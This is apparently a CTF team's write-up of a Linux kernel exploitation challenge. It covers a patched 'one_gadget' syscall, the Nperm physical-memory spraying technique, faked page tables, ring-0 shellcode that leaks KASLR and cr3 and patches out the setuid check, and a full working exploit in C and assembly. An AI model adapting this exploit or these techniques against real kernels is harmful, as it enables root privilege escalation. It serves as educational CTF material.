+++
title = 'totally-realistic-definitely-very-easy-kernel-one-gadget - pothloe CTF 2026'
date = 2026-12-29T13:30:59+01:00
draft = false
author = 'leave, prosti'
summary = 'kernel pwn challenge authored by @unvariant that we first-blooded at pothloe CTF 2026'
tags = [
    'linux',
    'x86'
]
toc = true
+++


## Challenge overview

The challenge introduces various patches to both QEMU and linux, nowadays in the LLM era ndays are so easy to find and must be addressed in CTF challenges. And also QEMU hasn't patched our https://kqx.io/post/qemu-0day yet.

The only relevant patch for the challenge is the following:

```c
__attribute__((naked, noreturn)) void do_one_gadget(unsigned long offset,
						    unsigned int value)
{
	asm volatile(
		// clang-format off
".intel_syntax noprefix\n"
"    push 0\n"
"    popfq\n"
"    lea rax, [rip + do_one_gadget]\n"
"    add rax, rdi\n"
"    xor ebx, ebx\n"
"    xor ecx, ecx\n"
"    xor edx, edx\n"
"    xor ebp, ebp\n"
"    xor esp, esp\n"
"    xor edi, edi\n"
"    xor r8d, r8d\n"
"    xor r9d, r9d\n"
"    xor r10d, r10d\n"
"    xor r11d, r11d\n"
"    xor r12d, r12d\n"
"    xor r13d, r13d\n"
"    xor r14d, r14d\n"
"    xor r15d, r15d\n"
"    wrgsbase rdx\n"
"    swapgs\n"
"    wrgsbase rdx\n"
"    swapgs\n"
"    wrfsbase rdx\n"
"    jmp rax\n"
".att_syntax prefix\n"
		// clang-format on
	);
}

SYSCALL_DEFINE2(one_gadget, unsigned long, offset, unsigned long, value)
{
	if (value > U32_MAX) {
		return -EINVAL;
	}
	do_one_gadget(offset, value);
}

```

pretty straight-forward: context reset and a jump displaced from the kernel image.


## The idea
The syscall lets us take the jump with **esi** still controlled, and looking for gadgets this one looks particularly interesting:

![cr3 gadget](/images/one_gadget/gadget.jpg)

If we control page tables, we control kernel code, granting us ring 0 shellcode. <br>
The only question is whether we can manage to fake everything in physical memory and then restore the context back (spoiler: we can).

## Getting shellcode
### Physical memory control
Given that pagetables obviously work on physical addresses we need some user-known physical address that we can control in order to fake pagetables and inject shellcode. Turns out that [Nperm](https://github.com/google/security-research/blob/master/pocs/linux/kernelctf/CVE-2025-38477_cos/docs/novel-techniques.md#leave-payload-next-to-kernel-resource-nperm) comes in handy (incredible work by **@n132** and **@kylebot**). <br>
What **Nperm** basically does is forcing the kernel to reclaim for userland some pages that were released during early boot stage and left mapped in kernelspace, this allows an attacker to have a huge space (tons of pages!) of user controlled data at a constant offset from kbase. But what is useful for us in this challenge is that those pages have very predictable physical addresses. <br>

```c
static void nperm() {
    int pid = fork();
    size_t step_size = 0x200000;
    if (pid == 0) {
        char *buf = calloc(1,step_size);
        for(int i = 0 ; i < step_size / 0x1000 ; i++)
            memcpy(buf+i*0x1000,payload,0x1000);      // here
        for (unsigned long i = 0; i < 0x100000; i++) {
            char* addr = mmap(0,step_size,PROT_READ|PROT_WRITE,MAP_ANONYMOUS|MAP_PRIVATE|MAP_POPULATE,-1,0);
            memcpy(addr,buf,step_size);
            if(addr<0)
                break;
        }
        exit(0);
    }
    if (pid) waitpid(pid, 0, 0);
    else { puts("dead"); exit(-1);}
}
```

This code reliably puts our `payload` at physical address `0x200000`.

### Pagetables & shellcode
Now that we a have fixed physical page we arbitrarly control, it's time to fake pagetables and inject the shellcode. <br>
We could do some smart things here and build proper pagetables with proper shellcode, but who cares? An exploit is smart if it works, and overlapping all the pagetable levels and the shellcode itself in the same single page works (if you don't care about reliabilty 🕊).

```c
for (int i=0x120; i<PAGE_SIZE; i+=8)
    *(ul*) &payload[i] = NPERM_PHYS | 0x63;
*(ul*) &payload[8] = (NPERM_PHYS) | 0x63;
*(ul*) &payload[0x10] = 0x9c000 | 0x63;

memcpy(&payload[0x20], shellcode, sizeof(shellcode));

nperm();
```

the `0x20` offset to inject the shellcode is needed because that's the offset page of the instruction after the `mov cr3, esi` gadget, so exactly where our shellcode will start.


## @prosti's hatred of sleep
I managed to get shellcode in less than two hours, but been busy and had to drop the challenge untill the next day, so gave everything to **@prosti** who did crazy work from 1 A.M. to 4 A.M. <br>
The obvious solution would be to use the ring 0 shellcode to root a process or backdoor a syscall and then restore the context. But **@prosti** got excited at a particular line in the `run.sh` file: 

```sh
    -drive  "id=flag,format=raw,file="$flag",if=none,readonly=on" \
    -device "virtio-blk-pci,drive=flag" \
```

It's obvious, isn't it? <br>
We already covered various shenanigans for techniques based on I/O ports [here](https://kqx.io/post/fw_cfg), but prosti came up with another payload to read directly from the virtio disk by resetting it to legacy mode, we'll document it soon™️.

So yeah exploit working and challenge solved while I was sleeping, but I still wanted to work on the intended shellcode and managed to get it working in two hours and a half. <br>

## The shellcode
Let's enumerate what we have to do:
 - fix **gs**;
 - backdoor a syscall;
 - ret2user:
   - fix stack;
   - fix **cr3** on a context switching function

The last point might sound confusing: given that when we'll fix **cr3** with the correct **pgd** the kernel code will come back to it's original state (and no longer our shellcode), we have to make sure that the instruction after `mov cr3, ...` will be a convenient gadget to return to user mode. This might still be confusing, but bare with me and let's break down in smaller steps our shellcode:

 - leak phys kbase to:
    - leak **gs**;
    - backdoor `setuid`;
 - scan physical memory for `task_struct` to:
   - leak stack;
   - leak kaslr;
   - leak `task->mm->pgd` for **cr3**
 - jump to our beloved `swapgs_restore_regs_and_return_to_usermode-4` where we'll put `mov cr3, r15` which will make the actual kernel code appear and start the context switching routine. (that -4 comes from the size of the injected gadget `mov cr3, r15`)

```asm
%define ARB             0xffffffffffe02000
%define CONTROLLER      0xfffffffffffff010

; leak phys kbase
    mov rsp, ARB
    mov rbp, [rsp]
    sub rbp, 0xee1063       ; rbp now has phys kbase
```

The `ARB` virtual address is at `&payload[0x10]` that we initially set it to **0x9c000**, if you don't know this trick, check it out [here](https://github.com/google/security-research/blob/ca13fc6d5e7184b13bb82a91dd3a6fa2430fdbd7/pocs/linux/kernelctf/CVE-2023-6560_mitigation/docs/exploit.md#leak-through-write). We will later use `CONTROLLER` as the address of `ARB`'s **PTE** to navigate physical memory.

```asm
 ; leak gs
    mov rax, CONTROLLER
    lea rbx, [rbp + GS_PAGE]
    mov qword [rax], rbx
    mov rbx, ARB
    invlpg [rbx]
    mov rax, [rbx+GS_OFFSET]
    wrgsbase rax
```
**gs**' address is in the kernel image, so based on phys kbase we can leak it.


```asm
; look for task->comm
    mov rcx, 0x1000063               ; current page
    mov r15, 0x6c6170656c6c6170 ; "pallepal"

.loop_page:
    mov rax, CONTROLLER
    mov qword [rax], rcx
    mov rbx, ARB
    invlpg [rbx]

    mov rdx, 0                  ; current offset
.loop_offset:
    cmp qword [rbx+rdx], r15
    je .found

    add rdx, 8
    cmp rdx, 0x1000
    jne .loop_offset

    add rcx, 0x1000
    jmp .loop_page


.found:
    nop

    ; get task
    sub rcx, 0x63
    add rcx, rdx
    sub rcx, COMM_OFFSET                ; rcx = task phys page
    mov rdx, rcx
    and rcx, 0xfffffffffffff000
    sub rdx, rcx
    or rcx, 0x63

    mov rax, CONTROLLER
    mov qword [rax], rcx
    mov rbx, ARB
    invlpg [rbx]
```
In userland we set the process name to "pallepallepalle" with `prctl(PR_SET_NAME, "pallepallepalle\0", NULL, NULL, NULL);` to have a needle to look for in physical memory to leak the current task's address.


```asm
; restore stack
    mov rsp, [rbx+rdx+STACK_OFFSET]
    add rsp, 0x3f58
```
read `current->stack`

``` asm
; leak kaslr
    mov r8, [rbx+rdx+LEAK_KASLR]        
    sub r8, 0x2ad3e0                    ; r8 = kaslr leak
```
I don't know exactly which field of `task_struct` this is but it's just a **kaslr** leak.

```asm
; leak cr3
    mov r15, [rbx+rdx+MM_OFFSET]
    and r15, 0x000000000fffffff         ; r15 = mm phys addr
    mov r14, r15
    and r14, 0xfffffffffffff000         ; r14 = mm phys page
    mov r13, r15
    sub r13, r14                        ; r13 = mm page offset
    or r14, 0x63

    mov rax, CONTROLLER
    mov qword [rax], r14
    mov rbx, ARB
    invlpg [rbx]

    mov r15, [rbx+r13+PGD_OFFSET]
    and r15, 0x000000000fffffff         ; r15 = cr3
```
read `current->mm->pgd` to leak cr3 and apply a mask to convert the virtual address to the physical one.

```asm
; setuid patch
    mov rax, CONTROLLER
    lea rbx, [rbp + SETUID_PAGE]
    or rbx, 0x63
    mov qword [rax], rbx
    mov rbx, ARB
    invlpg [rbx]
    mov rax, 0x9090909090909090
    mov qword [rbx+SETUID_OFFSET], rax
    mov byte [rbx+SETUID_OFFSET+8], 0x90
```
`nop`ing a check in the setuid syscall to always allow `setuid(0)`

```asm
 ; jump to cr3 swap back
    lea rax, [r8 + SWAPGS_OFFSET - 4]
    jmp rax                             ; 4 is mov cr3, r15 len
```
we'll set up our original `payload` to make a `mov cr3, r15` end up at that address, which will then start the ret2user routine.

## Full exploit
```c
#define DBG
#include "kpwn.c"

#define SYS_one_gadget      473
#define OFFSET_CR3          0xfffffffffffae76d

#define NPERM_PHYS          0x200000

char payload[PAGE_SIZE];
char shellcode[] = {0x48, 0xc7, 0xc4, 0x0, 0x20, 0xe0, 0xff, 0x48, 0x8b, 0x2c, 0x24, 0x48, 0x81, 0xed, 0x63, 0x10, 0xee, 0x0, 0x48, 0xc7, 0xc0, 0x10, 0xf0, 0xff, 0xff, 0x48, 0x8d, 0x9d, 0x63, 0xc0, 0x9b, 0x0, 0x48, 0x89, 0x18, 0x48, 0xc7, 0xc3, 0x0, 0x20, 0xe0, 0xff, 0xf, 0x1, 0x3b, 0x48, 0x8b, 0x83, 0xe0, 0x9, 0x0, 0x0, 0xf3, 0x48, 0xf, 0xae, 0xd8, 0xb9, 0x63, 0x0, 0x0, 0x1, 0x49, 0xbf, 0x70, 0x61, 0x6c, 0x6c, 0x65, 0x70, 0x61, 0x6c, 0x48, 0xc7, 0xc0, 0x10, 0xf0, 0xff, 0xff, 0x48, 0x89, 0x8, 0x48, 0xc7, 0xc3, 0x0, 0x20, 0xe0, 0xff, 0xf, 0x1, 0x3b, 0xba, 0x0, 0x0, 0x0, 0x0, 0x4c, 0x39, 0x3c, 0x13, 0x74, 0x16, 0x48, 0x83, 0xc2, 0x8, 0x48, 0x81, 0xfa, 0x0, 0x10, 0x0, 0x0, 0x75, 0xed, 0x48, 0x81, 0xc1, 0x0, 0x10, 0x0, 0x0, 0xeb, 0xcb, 0x90, 0x48, 0x83, 0xe9, 0x63, 0x48, 0x1, 0xd1, 0x48, 0x81, 0xe9, 0x48, 0x7, 0x0, 0x0, 0x48, 0x89, 0xca, 0x48, 0x81, 0xe1, 0x0, 0xf0, 0xff, 0xff, 0x48, 0x29, 0xca, 0x48, 0x83, 0xc9, 0x63, 0x48, 0xc7, 0xc0, 0x10, 0xf0, 0xff, 0xff, 0x48, 0x89, 0x8, 0x48, 0xc7, 0xc3, 0x0, 0x20, 0xe0, 0xff, 0xf, 0x1, 0x3b, 0x48, 0x8b, 0x64, 0x13, 0x20, 0x48, 0x81, 0xc4, 0x58, 0x3f, 0x0, 0x0, 0x4c, 0x8b, 0x84, 0x13, 0x50, 0x2, 0x0, 0x0, 0x49, 0x81, 0xe8, 0xe0, 0xd3, 0x2a, 0x0, 0x4c, 0x8b, 0xbc, 0x13, 0xf0, 0x4, 0x0, 0x0, 0x49, 0x81, 0xe7, 0xff, 0xff, 0xff, 0xf, 0x4d, 0x89, 0xfe, 0x49, 0x81, 0xe6, 0x0, 0xf0, 0xff, 0xff, 0x4d, 0x89, 0xfd, 0x4d, 0x29, 0xf5, 0x49, 0x83, 0xce, 0x63, 0x48, 0xc7, 0xc0, 0x10, 0xf0, 0xff, 0xff, 0x4c, 0x89, 0x30, 0x48, 0xc7, 0xc3, 0x0, 0x20, 0xe0, 0xff, 0xf, 0x1, 0x3b, 0x4e, 0x8b, 0x7c, 0x2b, 0x68, 0x49, 0x81, 0xe7, 0xff, 0xff, 0xff, 0xf, 0x48, 0xc7, 0xc0, 0x10, 0xf0, 0xff, 0xff, 0x48, 0x8d, 0x9d, 0x0, 0x80, 0x27, 0x0, 0x48, 0x83, 0xcb, 0x63, 0x48, 0x89, 0x18, 0x48, 0xc7, 0xc3, 0x0, 0x20, 0xe0, 0xff, 0xf, 0x1, 0x3b, 0x48, 0xb8, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x48, 0x89, 0x83, 0x6f, 0xa, 0x0, 0x0, 0xc6, 0x83, 0x77, 0xa, 0x0, 0x0, 0x90, 0x49, 0x8d, 0x80, 0xac, 0x15, 0x0, 0x0, 0xff, 0xe0};

static void nperm() {
    int pid = fork();
    size_t step_size = 0x200000;
    if (pid == 0) {
        char *buf = calloc(1,step_size);
        for(int i = 0 ; i < step_size / 0x1000 ; i++)
            memcpy(buf+i*0x1000,payload,0x1000);      // here
        for (unsigned long i = 0; i < 0x100000; i++) {
            char* addr = mmap(0,step_size,PROT_READ|PROT_WRITE,MAP_ANONYMOUS|MAP_PRIVATE|MAP_POPULATE,-1,0);
            memcpy(addr,buf,step_size);
            if(addr<0)
                break;
        }
        exit(0);
    }
    if (pid) waitpid(pid, 0, 0);
    else { puts("dead"); exit(-1);}
}


int main() {
    for (int i=0x120; i<PAGE_SIZE; i+=8)
        *(ul*) &payload[i] = NPERM_PHYS | 0x63;
    *(ul*) &payload[8] = (NPERM_PHYS) | 0x63;
    *(ul*) &payload[0x10] = 0x9c000 | 0x63;

    memcpy(&payload[0x20], shellcode, sizeof(shellcode));

    *(int*) &payload[0x5ac] = 0xdf220f41;   // mov cr3, r15

    nperm();
    
    prctl(PR_SET_NAME, "pallepallepalle\0", NULL, NULL, NULL);

    asm volatile(
        ".intel_syntax noprefix\n"
        "mov rax, %0\n"
        "mov rdi, %1\n"
        "mov rsi, %2\n"
        "syscall\n"
        "mov rax, 0x40feb8\n"
        "wrfsbase rax\n"
        ".att_syntax prefix\n"
        :
        : "m" (*(const void**) SYS_one_gadget), "m" (*(const void**) OFFSET_CR3), "m" (*(const void**) NPERM_PHYS) 
        : "rax", "rsi", "rdi"
    
    );


    setuid(0);
    system("cat /dev/vda");

    stop("finished");
    return 0;
}
```

```asm
%define ARB             0xffffffffffe02000
%define CONTROLLER      0xfffffffffffff010
%define GS_PAGE         0x9bc063
%define GS_OFFSET       0x9e0

%define COMM_OFFSET     0x748
%define STACK_OFFSET    0x20
%define MM_OFFSET       0x4f0
%define PGD_OFFSET      0x68

%define LEAK_KASLR      0x250

%define SETUID_PAGE     0x278000
%define SETUID_OFFSET   0xa6f

%define SWAPGS_OFFSET   0x15b0

bits 64
    ; leak phys kbase
    mov rsp, ARB
    mov rbp, [rsp]
    sub rbp, 0xee1063       ; rbp now has phys kbase


    ; leak gs
    mov rax, CONTROLLER
    lea rbx, [rbp + GS_PAGE]
    mov qword [rax], rbx
    mov rbx, ARB
    invlpg [rbx]
    mov rax, [rbx+GS_OFFSET]
    wrgsbase rax


    ; look for task->comm
    mov rcx, 0x1000063               ; current page
    mov r15, 0x6c6170656c6c6170 ; "pallepal"

.loop_page:
    mov rax, CONTROLLER
    mov qword [rax], rcx
    mov rbx, ARB
    invlpg [rbx]

    mov rdx, 0                  ; current offset
.loop_offset:
    cmp qword [rbx+rdx], r15
    je .found

    add rdx, 8
    cmp rdx, 0x1000
    jne .loop_offset

    add rcx, 0x1000
    jmp .loop_page


.found:
    nop

    ; get task
    sub rcx, 0x63
    add rcx, rdx
    sub rcx, COMM_OFFSET                ; rcx = task phys page
    mov rdx, rcx
    and rcx, 0xfffffffffffff000
    sub rdx, rcx
    or rcx, 0x63

    mov rax, CONTROLLER
    mov qword [rax], rcx
    mov rbx, ARB
    invlpg [rbx]

    ; restore stack
    mov rsp, [rbx+rdx+STACK_OFFSET]
    add rsp, 0x3f58

    ; leak kaslr
    mov r8, [rbx+rdx+LEAK_KASLR]        
    sub r8, 0x2ad3e0                    ; r8 = kaslr leak

    ; leak cr3
    mov r15, [rbx+rdx+MM_OFFSET]
    and r15, 0x000000000fffffff         ; r15 = mm phys addr
    mov r14, r15
    and r14, 0xfffffffffffff000         ; r14 = mm phys page
    mov r13, r15
    sub r13, r14                        ; r13 = mm page offset
    or r14, 0x63

    mov rax, CONTROLLER
    mov qword [rax], r14
    mov rbx, ARB
    invlpg [rbx]

    mov r15, [rbx+r13+PGD_OFFSET]
    and r15, 0x000000000fffffff         ; r15 = cr3

    ; setuid patch
    mov rax, CONTROLLER
    lea rbx, [rbp + SETUID_PAGE]
    or rbx, 0x63
    mov qword [rax], rbx
    mov rbx, ARB
    invlpg [rbx]
    mov rax, 0x9090909090909090
    mov qword [rbx+SETUID_OFFSET], rax
    mov byte [rbx+SETUID_OFFSET+8], 0x90
    

    ; jump to cr3 swap back
    lea rax, [r8 + SWAPGS_OFFSET - 4]
    jmp rax                             ; 4 is mov cr3, r15 len
```

## Final notes
We had a great time solving this challenge with a really cool technique the goat **@unvariant** has found. Also it was a chance to depeen our **IOPL** technique

We actually flagged the remote with **@prosti**'s unintended because my solve it's pretty unreliable and the remote was expecting 95% reliability. <br>
However:

![reliability](/images/one_gadget/reliability.png)
